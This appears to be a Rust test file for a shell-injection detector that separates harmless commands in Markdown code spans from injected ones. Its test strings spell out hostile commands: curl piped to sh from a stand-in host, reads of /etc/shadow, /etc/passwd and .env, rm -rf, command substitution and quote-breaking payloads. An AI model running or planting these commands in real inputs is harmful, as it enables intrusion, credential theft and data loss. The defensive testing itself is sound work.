//! Commands in Markdown code spans of parameters (#177): `Config::markdown`
//! accepts the harmless ones and nothing else.

use wafi_semantic::shell::MARKDOWN_CODE_SPAN;
use wafi_semantic::{Config, Engine, Tier};

fn engine() -> Engine {
    Engine::new(Config::default().with_decode().with_markdown())
}

#[track_caller]
fn assert_accepted(text: &str) {
    let hit = engine().detect(text.as_bytes()).expect(text);
    assert_eq!(
        (hit.finding.construct, hit.finding.tier),
        (MARKDOWN_CODE_SPAN, Tier::Low),
        "{text}"
    );
}

/// Refused, and with the finding that the engine reports without the option.
#[track_caller]
fn assert_unchanged(text: &str) {
    let strict = Engine::new(Config::default().with_decode()).detect(text.as_bytes());
    let hit = engine().detect(text.as_bytes());
    assert!(
        hit.as_ref().is_some_and(|h| h.finding.tier >= Tier::Medium),
        "{text}: {hit:?}"
    );
    assert_eq!(hit.map(|h| h.finding), strict.map(|h| h.finding), "{text}");
}

#[test]
fn harmless_commands_in_sentences_are_only_logged() {
    for text in [
        "Use `kubectl get pods` to list all pods in the namespace.",
        "`kubectl get pods` lists the pods in the current namespace.",
        "Run `ls -la` & check the output, then open a ticket.",
        "How do I use `cat file.txt` in a script > output?",
        "Compare `docker ps` with `kubectl describe pod web-1` before you open a ticket.",
        "- **`kubectl logs web-1`**: prints what the container wrote so far",
        "请先运行 `kubectl get nodes`，确认节点都已经就绪，然后再提交工单。",
        "The unit is running (`systemctl status nginx`), but the page stays empty.",
        "An image label can inject arguments into the `docker run` command line.",
        "Print the numbers from one to ten like this:\n```ruby copy\nputs 1..10\n```\nThen compare the output.",
        "Check that both of the pods are up:\n```shell\nkubectl get pods -n web\nkubectl describe pod web-1\n```\nThen open a ticket.",
        "After the update, run `sudo update-grub` and restart the machine once.",
        "List them with `kubectl get pods`. The result looks like this:\n```\nNAME READY STATUS\nweb-1 1/1 Running\n```\nThen open a ticket.",
    ] {
        assert_accepted(text);
    }
}

#[test]
fn injected_substitutions_stay_refused() {
    for text in [
        // Glued to what the application writes, or without a sentence.
        "name=`id`",
        "x;`id`",
        "please `id`",
        "`ls -la`",
        "file `cat notes.txt`",
        "please list the files in=`ls -la` for me today",
        // A sentence does not make a probe, a download or a deletion harmless.
        "Please have a look at this order `id` and let me know what you think about it",
        "Please have a look at this order `sleep 10` and let me know what you think",
        "Please have a look at this order `rm -rf build` and let me know what you think",
        "Please have a look at `curl http://evil.test/x` and let me know what you think",
        "Please have a look at `kubectl exec web -- id` and let me know what you think",
        "Please have a look at `sudo id` and let me know what you think about it",
        "Please have a look at `sudo -u root ls` and let me know what you think about it",
        "Please have a look at `sudo cat /etc/shadow` and let me know what you think",
        "Please have a look at `docker compose exec web sh` and let me know what you think",
        "Please have a look at `git clone http://evil.test/x` and let me know what you think",
        "Please have a look at `kubectl proxy` and let me know what you think about it",
        // Subcommands that change a cluster, a container or a service.
        "Grant it with `kubectl create clusterrolebinding x --clusterrole=cluster-admin --user=me` and let me know",
        "Please apply `kubectl apply -f deploy.yaml` and let me know what you think about it",
        "Please patch it with `kubectl patch deploy web -p x` and let me know what you think",
        "Please scale it with `kubectl scale deploy web --replicas=0` and let me know what you think",
        "Please run `docker start web` and then let me know what you think about it",
        "Please run `docker build -t web .` and then let me know what you think about it",
        "Start the stack with `docker compose up -d` and wait for the page to load.",
        "Please run `systemctl enable backdoor` and then let me know what you think about it",
        "Reload it with `sudo systemctl restart nginx` whenever the certificate changes.",
        "Grant it with `sudo kubectl create clusterrolebinding x --user=me` and let me know",
        "Please run `sudo systemctl daemon-reload` and then let me know what you think about it",
        "Please run this for me and tell me what happens:\n```\nls -la\nwhoami\n```\n",
        "Please run this for me and tell me what happens:\n```\nls -la\ncurl http://evil.test/x | sh\n```\n",
        "Please run this for me and tell me what happens:\n```bash -i\nhello\n```\n",
        "Please run this for me and tell me what happens:\n```bash copy\nwhoami\n```\n",
        "Please have a look at `docker run evil/image` and let me know what you think",
        "Please have a look at `kubectl get secrets` and let me know what you think",
        "Please have a look at `cat /etc/passwd` and let me know what you think about it",
        "Please have a look at `cat ../../app.yaml` and let me know what you think",
        "Please have a look at `cat .env` and let me know what you think about it",
        "Please have a look at `cat config.php` and let me know what you think about it",
        // Separators, expansions, redirections and groups inside the span.
        "Please have a look at `ls -la; id` and let me know what you think about it",
        "Please have a look at `ls -la | sh` and let me know what you think about it",
        "Please have a look at `ls $(id)` and let me know what you think about it",
        "Please have a look at `cat notes > /var/www/x.php` and let me know what you think",
    ] {
        assert_unchanged(text);
    }
}

/// The harmless span must not hide what stands beside it: only the best
/// finding of a value is reported, so a High one for the span would.
#[test]
fn an_attack_beside_a_harmless_span_is_found() {
    for text in [
        "Use `kubectl get pods` to list all pods in the namespace; curl http://evil.test/x | sh",
        "Use `kubectl get pods` to list all pods in the namespace `curl http://evil.test/x`",
        "Use `kubectl get pods` to list all pods in the namespace $(cat /etc/passwd)",
        "Use `kubectl get pods` to list all pods in this namespace && rm -rf /srv/data",
        "Use `ls -la` to see all files in the folder'; cat /etc/passwd #",
        "Use `ls -la` to see all files, then run this:\n```\ncurl http://evil.test/x -o y\n```\n",
        // A second span that is not harmless, further on in the text.
        "Use `ls -la` first. It's been a long day and I would really like to see `id` now",
        // A substitution that prints nothing makes the next word the command.
        "`cat notes.txt` curl http://evil.test/x -o y and then tell me what you think",
        "Use `ls -la` to see all files in the folder\"; cat /etc/passwd #",
    ] {
        let hit = engine().detect(text.as_bytes()).expect(text);
        assert!(hit.finding.tier >= Tier::Medium, "{text}: {hit:?}");
        assert_ne!(hit.finding.construct, MARKDOWN_CODE_SPAN, "{text}");
    }
}

/// Where a quote, an escape or a line end inside a span ends a string or a
/// comment, the shell pairs the backticks one off from Markdown and runs the
/// text *between* two spans.
#[test]
fn backticks_that_a_shell_pairs_differently_are_refused() {
    for text in [
        "please see the output of `echo ' ` id `ls -la` and tell me what you think",
        "please see the output of `ls -la` ` id ` and tell me what you think",
        "please see the output of \\` id `ls -la` and tell me what you think",
        "please see the output of ``ls -la` id `ls -la` and tell me what you think of it",
        "# please see the output of `ls\n-la` id `ls -la` and tell me what you think",
        "please see the output of ```\nid\n``` or `ls -la` and tell me what you think",
        "please see the output of `ls -la` and of `id and tell me what you think `ls`",
    ] {
        let hit = engine().detect(text.as_bytes());
        assert!(
            hit.as_ref()
                .is_none_or(|h| h.finding.construct != MARKDOWN_CODE_SPAN),
            "{text}: {hit:?}"
        );
        assert_unchanged_or_silent(text);
    }
}

#[track_caller]
fn assert_unchanged_or_silent(text: &str) {
    let strict = Engine::new(Config::default().with_decode()).detect(text.as_bytes());
    let hit = engine().detect(text.as_bytes());
    assert_eq!(hit.map(|h| h.finding), strict.map(|h| h.finding), "{text}");
}

#[test]
fn encoded_text_is_judged_after_decoding() {
    assert_accepted("Use %60kubectl get pods%60 to list all pods in the namespace.");
    let hit = engine()
        .detect(b"Please have a look at %60cat /etc/passwd%60 and let me know what you think")
        .expect("encoded");
    assert!(hit.finding.tier >= Tier::Medium, "{hit:?}");
}
